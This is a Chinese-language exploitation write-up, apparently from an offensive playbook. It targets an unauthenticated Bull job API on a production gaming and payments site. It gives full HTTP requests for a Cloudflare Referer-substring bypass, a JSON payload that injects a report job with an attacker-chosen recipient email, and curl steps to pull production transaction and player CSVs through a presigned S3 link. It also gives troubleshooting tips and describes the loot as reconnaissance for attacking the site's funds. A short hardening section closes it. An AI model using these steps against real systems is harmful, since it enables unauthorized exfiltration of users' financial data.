# Bull 调度面未鉴权 job 注入 → 报表经邮件 + 7 天预签名 S3 外带

## 一、漏洞形态

生产 Bull 调度子域 `dashboard.<主域>` 同时挂了两套入口：

| 入口 | 鉴权 | 能力 |
|---|---|---|
| `/dashboard/**`（Bull Board UI） | HTTP Basic | 队列查看/重放/清空 |
| `/api/v1/job/<action>`（自研 job 调度 API） | **无** | 直接向指定队列注入 job |

`POST /api/v1/job/add-download-reports-job` 把整个 `DownloadReportJob` payload 交给客户端：

- `data.reportName`：报表类型（`getBankingTransaction` / `getPlayers` / `topTenPlayers` / `gameReport`）
- `data.filters`：`startDate` / `endDate` / `purpose` / `paymentProvider`
- `data.reportFields`：CSV 列名 → 数据库字段的映射（决定导出哪些列）
- `data.adminEmail`：**收件人，完全由客户端指定**
- `data.adminId` / `adminUserName`：只做落库标记，不做身份校验

worker 真实消费该 job → 生成 CSV → 上传 S3 → 发送邮件（`From: support@<主域>`，主题 `Download Report`），
邮件正文是 `https://<bucket>.s3.<region>.amazonaws.com/reports/<reportname>_<epoch_ms>.csv?X-Amz-Algorithm=...&X-Amz-Expires=604800&X-Amz-Signature=...`。
链接 **7 天有效、匿名可读**，构成完整外带闭环。

## 二、前置条件

1. 能访问 `dashboard.<主域>`。前置 Cloudflare 时，其访问规则只校验 **Referer 是否包含主域子串**，
   带 `Referer: https://<主域>/`（或 `https://evil.com/<主域>`）+ 浏览器 UA 即可直达源站。
2. 一个可收信的邮箱（自建一次性邮箱即可，无需注册目标站点）。
3. **不需要** Cookie / Authorization / Basic。

## 三、复现步骤（实测）

### 1. 基线：确认 CF 口径

```
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://dashboard.<主域>/api/v1/job/add-download-reports-job
# 无 Referer/UA → 403，约 5667B 的 CF 拦截页；补 UA+Referer → 进入业务层
```

### 2. 注入报表 job（关键一步，零凭据）

```
POST /api/v1/job/add-download-reports-job HTTP/1.1
Host: dashboard.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36
Referer: https://<主域>/
Content-Type: application/json

{
  "name": "DownloadReportJob",
  "data": {
    "reportName": "getBankingTransaction",
    "reportFields": {
      "From_id": "from_id",
      "To_id": "to_id",
      "To": "username",
      "Payment Provider": "payment_provider",
      "Transaction Id": "transaction_id",
      " Purchase Amount": "amount",
      "GC Coins": "gccoin",
      "Purpose": "purpose",
      "Payment Type": "paymentType",
      "Status": "status",
      "Date": "date",
      "SC Coins": "sccoin"
    },
    "filters": {
      "startDate": "2031-01-01",
      "endDate": "2031-01-02",
      "paymentProvider": "Offline"
    },
    "adminEmail": "<你的邮箱>",
    "adminId": 1,
    "adminUserName": "x"
  },
  "options": { "attempts": 1 }
}
```

响应：

```
HTTP/1.1 200 OK
{"data":{"success":true,"message":"Your report is being generated. You will receive an email with the download link shortly."},"errors":[]}
```

注意点：

- `reportFields` 的 key 就是 CSV 表头原文，**带前导空格的 `" Purchase Amount"` 要原样保留**；
- `startDate/endDate` 用远期空区间（如 2031）只产出表头，是**无副作用验证通道**的推荐姿势；
- `paymentProvider` 取值随目标开通的通道而变（`Offline`、或注入 job 详情里看到的实际 provider 名），
  留空/写错通常只是查不到数据，不影响 job 被消费。

### 3. 确认 job 真被 worker 消费（不是空回显）

调度面板的队列视图仍需 Basic，用它做**观察**（注入本身不需要）：

```
GET /dashboard/api/queues?activeQueue=download-csv-report-queue&status=latest&page=1&jobsPerPage=5
Authorization: Basic <REDACTED>
```

判据：列表出现新的 `DownloadReportJob` id；`GET /dashboard/api/queues/download-csv-report-queue/<id>` 里
`processedOn` / `finishedOn` 均有值，`returnValue` 为 `"Report sent via email"`，即已被真实消费。

对照通道：`POST /dashboard/api/queues/download-csv-report-queue/add`（Bull Board 原生加 job）
带同一 Basic 凭据也能注入且同样 finished 发信 —— 说明这是**队列层能力**，不是某条路径的偶发回显。

### 4. 收信 + 下载

```
From: support@<主域>
Subject: Download Report
Body:  https://<bucket>.s3.us-east-1.amazonaws.com/reports/getbankingtransaction_<epoch_ms>.csv
       ?X-Amz-Algorithm=AWS4-HMAC-SHA256&...&X-Amz-Expires=604800&X-Amz-Signature=...
```

```
curl -sk '<预签名URL>' -o report.csv
# 200, Content-Type: text/csv
# 空区间时的表头：
# From_id,To_id,To,Payment Provider,Transaction Id, Purchase Amount,GC Coins,Purpose,Payment Type,Status,Date,SC Coins
```

### 5. 可选报表与情报价值

| reportName | 内容 |
|---|---|
| `getBankingTransaction` | 银行/游戏币交易流水，含 From/To 用户、payment_provider、transaction_id、amount、purpose、status、date → **出款对账账本** |
| `getPlayers` | 玩家清单（可配字段） |
| `topTenPlayers` | 头部玩家 |
| `gameReport` | 游戏维度报表 |

配合 `filters.startDate/endDate` 可按日切取，`purpose` / `paymentProvider` 可做维度切片；
这是打资金面时做**对账面侦察**（通道名、币种、金额分布、结算状态）的低成本通道。

## 四、判据

- `POST /api/v1/job/add-download-reports-job` 无任何认证头 → 200 + `data.success=true`；
- 队列里对应 job 的 `processedOn/finishedOn` 非空 → 不是只写 Redis 不消费；
- 邮箱收到 `support@<主域>` 的邮件且正文含 S3 预签名 URL；
- 该 URL 匿名 200 + `text/csv` → 数据真实落地、可外带。

四条齐备才算成立；只看到 200 不算。

## 五、失败时的常见原因

1. **403 且约 5.6KB**：CF 拦截页。Referer 必须是含主域子串的完整 URL，且要配浏览器 UA。
2. **200 但一直没邮件**：收件箱垃圾箱先看；`adminEmail` 写成非法地址；或该环境 worker 未运行
   （用队列视图看 job 是否堆积在 waiting）。
3. **404 / 405**：不同环境路由不同（同站 `add-load-games-job` 在未鉴权路径上返回 401，
   说明部分 action 仍被拦，只有报表类 action 全开），先枚举 `/api/v1/job/*` 再确定入口。
4. **S3 403**：URL 过期（>7 天）或从邮件复制时被换行截断签名，重新发一次 job 取新链接。
5. **CSV 只有表头**：日期区间内确实无数据，换真实区间；注意这会拉到**真实生产交易数据**，按授权范围操作。
6. **200 但 success=false / errors 非空**：`reportFields` 映射里有目标库不存在的列名，按队列里历史 job
   的 payload 抄字段（`GET /dashboard/api/queues/download-csv-report-queue/<id>`）。

## 六、边界（别写成分成功）

- 该通道只解决「**读**生产报表」，属于数据面/对账面侦察，**不等于**资金面打通；
- 本目标的 16 个队列里没有 payout / withdrawal / 提现代付队列，未由此完成任何资金下发；
- 报表里出现的是历史/在途交易记录，不能据此直接构造出款请求；
- 与相近条目的分工：CF 绕过见 `cf-waf-referer-substring-bypass-cron-scheduler-dashboard`（id=819），
  面板 Basic 凭据与队列写 API 见 `bull-dashboard-hardcoded-basic-cred-dev-to-prod`（id=839）；
  本条是**完全不需要凭据**的 job 注入 + 邮件/S3 外带链，三者可串联：819 过 CF → 本条（无凭据）外带 → 839（有凭据）看队列与内部 payload。

## 七、加固建议

- `/api/v1/job/*` 与面板同域暴露时必须复用同一鉴权中间件，禁止仅靠 CF Referer 规则；
- 报表任务的 `adminEmail` 不应由客户端直传，应绑定会话身份；
- 报表导出走授权 + 审批 + 水印，S3 链接缩短有效期并绑定请求方；
- 收件人域名白名单 + 单账号导出频次限制。
